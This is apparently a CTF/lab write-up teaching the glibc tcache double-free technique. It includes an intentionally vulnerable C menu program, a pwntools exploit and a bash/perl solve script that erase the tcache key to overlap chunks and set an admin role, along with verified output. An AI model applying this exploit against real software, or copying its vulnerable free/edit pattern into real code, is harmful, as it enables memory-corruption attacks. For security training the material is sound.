# Heap double free (tcache dup)

> **Category:** PWN · Heap · **Difficulty:** Intermediate · **Owner:** P3 · **Lab demo:** `solves/s10_double_free.py` (verified ✔, see [RESULTS.md](../../scripts/lab/RESULTS.md))
> **Related:** [Heap use-after-free (UAF)](../heap-use-after-free/README.md) · [Tcache poisoning (arbitrary allocation)](../tcache-poisoning/README.md)
> **Practice first:** exercise P10 in [EXERCISES.md](../../scripts/lab/EXERCISES.md) (local lab). The worked example below is its solution.

## Overview

- **What:** Freeing the same chunk twice puts it in a free list twice, so two later allocations return the same memory: two objects overlap.
- **Objective:** Get two live allocations on one chunk and use one to change the other.
- **Concepts:** tcache double-free check (`key` field), overlapping chunks.
- **Typical difficulty:** Intermediate.

## Recognition

- A free path that doesn't clear the pointer.
- glibc aborts with `free(): double free detected in tcache 2` on a plain double free.
- An edit function that works on freed notes.

## Prerequisites

- glibc heap basics: `malloc(n)` returns a chunk of size `(n + 8)` rounded up to 16 (min 0x20) with an 8-byte size field before the user data. Freed small chunks go to the per-thread **tcache** (7 per size) as a singly linked list.
- glibc ≥ 2.29 writes a random `key` at bytes 8–15 of a freed tcache chunk and aborts if it is still there on the next free.
- Lab binaries use the machine's own glibc (verified on 2.39; Kali currently ships 2.4x with the same tcache rules).

## Tools

| Tool | When / why | Key command |
|---|---|---|
| pwntools | Drive the menu, pack addresses | `io.sendlineafter(b'> ', b'1')` |
| pwndbg `heap` / `bins` / `vis_heap_chunks` | See chunks, tcache and fastbins live | `gdb ./chall` → break after free → `bins` |
| checksec | Which protections are on | `checksec --file=./chall` |

### Scripts and automation

- `challenges/pwn/scripts/pwn_triage.py ./chall` (protections, dangerous calls, win symbols, gadgets, suggested technique)
- Kali solutions build each payload with one `perl -e 'print pack("Q<", …)'` call: a payload split over several writes can be read in pieces by `read()`.

## Solving workflow

1. Allocate A, free A.
2. Clear A's key (edit-after-free), or free other chunks so A goes to the fastbin instead (fastbin dup: free A, B, A).
3. Free A again: the tcache list is A → A.
4. Allocate twice: both return A. Use one allocation to overwrite fields of the other.

**If that fails:**
- No edit-after-free → fill the 7 tcache slots, then do the classic fastbin A-B-A double free.
- Use the duplicated chunk for [tcache poisoning](../tcache-poisoning/README.md) to reach arbitrary memory.

## Worked example (verified in the local lab)

Menu program: notes (40 bytes, edit works after free) and a profile struct of the same chunk size whose `role` must be 0x1337.

Challenge files (`public/10/`): `10_double_free.c`, `chall`, `common.h`, `flag.txt`

<!-- BEGIN lab-source src/10_double_free.c -->
_Vulnerable code: `challenges/pwn/scripts/lab/src/10_double_free.c`_

```c
#define WITH_FLAG_FUNCTION
#include "common.h"
/* Double free: notes are freed without clearing the pointer and can still be edited.
   glibc's tcache refuses an obvious double free by checking the 'key' field (bytes 8-15 of the freed chunk),
   but edit-after-free can erase that key first. Two later allocations then return the same chunk. */
struct profile { char name[32]; long role; };                       /* 40 bytes -> 0x30 chunk */
static char *notes[4];
static struct profile *prof;
int main(void) {
    setup();
    for (;;) {
        int c = 0, i = 0;
        printf("1) new note  2) free note  3) edit note  4) new profile  5) check role  6) quit\n> ");
        if (scanf("%d%*c", &c) != 1) return 0;
        if (c >= 1 && c <= 3) { printf("index: "); if (scanf("%d%*c", &i) != 1 || i < 0 || i > 3) continue; }
        if (c == 1) { notes[i] = malloc(40); puts("ok"); }
        else if (c == 2 && notes[i]) { free(notes[i]); puts("freed"); }           /* BUG: pointer kept */
        else if (c == 3 && notes[i]) { printf("data: "); read(0, notes[i], 40); }  /* BUG: works after free */
        else if (c == 4) { prof = malloc(sizeof *prof); strcpy(prof->name, "guest"); prof->role = 0; puts("profile created"); }
        else if (c == 5 && prof) { if (prof->role == 0x1337) print_flag(); else printf("role %ld: not admin\n", prof->role); }
        else if (c == 6) return 0;
    }
}
```
<!-- END lab-source src/10_double_free.c -->

<!-- BEGIN demo-code s10 -->
_File: `challenges/pwn/scripts/lab/solves/s10_double_free.py`_

```python
"""10 Double free: free a note, erase its tcache key with edit-after-free, free it again. The tcache bin now
holds the same chunk twice, so the profile and a new note overlap: writing the note sets profile->role."""
from common import start, step, show, done, find_flag
from pwn import p64

_, io = start("10")
menu = lambda c, i=None: (io.sendlineafter(b"> ", str(c).encode()), i is not None and io.sendlineafter(b"index: ", str(i).encode()))
menu(1, 0); io.recvline()
menu(2, 0); io.recvline()
step("Free again right away: glibc notices (tcache key still set) and aborts")
_, test = start("10")
for c in (b"1", b"2", b"2"):
    test.sendlineafter(b"> ", c); test.sendlineafter(b"index: ", b"0")
show("plain double free", test.recvall(timeout=2).strip().splitlines()[-1])
step("Edit the freed note: overwrite next pointer and key (bytes 0-15) with zeros, then free again")
menu(3, 0); io.sendafter(b"data: ", b"\x00" * 16)
menu(2, 0); show("second free", io.recvline().strip())
step("Two allocations now return the same chunk: profile first, then note 1")
menu(4); io.recvline()
menu(1, 1); io.recvline()
menu(3, 1); io.sendafter(b"data: ", b"admin".ljust(32, b"\x00") + p64(0x1337))
menu(5)
out = io.recvuntil(b"> ")
show("check role", out)
done(find_flag(out))
```
<!-- END demo-code s10 -->

Output of the verified run:

<!-- BEGIN demo-output s10 -->
```text
$ python3 solves/s10_double_free.py
[*] Free again right away: glibc notices (tcache key still set) and aborts
    plain double free: b'free(): double free detected in tcache 2'
[*] Edit the freed note: overwrite next pointer and key (bytes 0-15) with zeros, then free again
    second free: b'freed'
[*] Two allocations now return the same chunk: profile first, then note 1
    check role: b'FLAG{erase_the_key_free_it_twice}\n\n1) new note  2) free note  3) edit note  4) new profile  5) check role  6) quit\n> '
[+] FLAG: FLAG{erase_the_key_free_it_twice}
```
<!-- END demo-output s10 -->

**Why it works:** after the key is zeroed the second free passes the check, so the profile and note 1 are the same chunk; writing note 1 sets the profile's role.

### Kali terminal solution

The same lab challenge solved from a Kali Linux terminal with standard tools (verified: the script below is run by `run_all.py` and must print the flag, see `RESULTS.md`).

<!-- BEGIN demo-kali s10 -->
_File: `challenges/pwn/scripts/lab/solves/s10_double_free.sh` (run from `solves/`)_

```bash
#!/usr/bin/env bash
# 10 Double free from a Kali terminal: new 0, free 0, zero the tcache key with edit-after-free, free 0 again,
# then profile + note 1 get the same chunk; note 1 writes role = 0x1337 (offset 32).
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
N=10; cd ../public/$N
pk() { perl -e 'print join "", map { /^s:(.*)/s ? $1 : /^z:(\d+)/ ? "\0" x $1 : /^A:(\d+)/ ? "A" x $1 : pack("Q<", hex) } @ARGV' -- "$@"; }
# pk builds one payload in a single write(): hex = 8-byte little-endian word, s:TEXT, z:N zero bytes, A:N letters
{ printf '1\n0\n2\n0\n3\n0\n'; sleep 0.3; pk z:16; sleep 0.3
  printf '2\n0\n4\n1\n1\n3\n1\n'; sleep 0.3; pk s:admin z:27 1337; sleep 0.3
  printf '5\n6\n'; } | ./chall | grep -ao 'profile created\|role [0-9]*\|FLAG{[^}]*}' | tee /tmp/o$N
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/o$N | head -1)"
```
<!-- END demo-kali s10 -->

Output of the verified run:

<!-- BEGIN demo-kali-output s10 -->
```text
$ bash solves/s10_double_free.sh
role 
role 
role 
role 
role 
profile created
role 
role 
role 
FLAG{erase_the_key_free_it_twice}
role 
[+] FLAG: FLAG{erase_the_key_free_it_twice}
```
<!-- END demo-kali-output s10 -->

## Troubleshooting and advanced approaches

### Common mistakes and dead ends

- Freeing twice without touching the key (instant abort).
- Overwriting the key and the next pointer with junk that later breaks malloc: zero both if you don't need the next pointer.

### Advanced techniques and variations

- Fastbin dup into a fake chunk (needs a matching size field near the target).
- House of Botcake: double free between tcache and unsorted bin for overlapping chunks.

## Quick reference

| Clue / situation | First action |
|---|---|
| double free detected in tcache | Clear the key first, or go via fastbin |
| Two pointers to one chunk | Overlap objects |
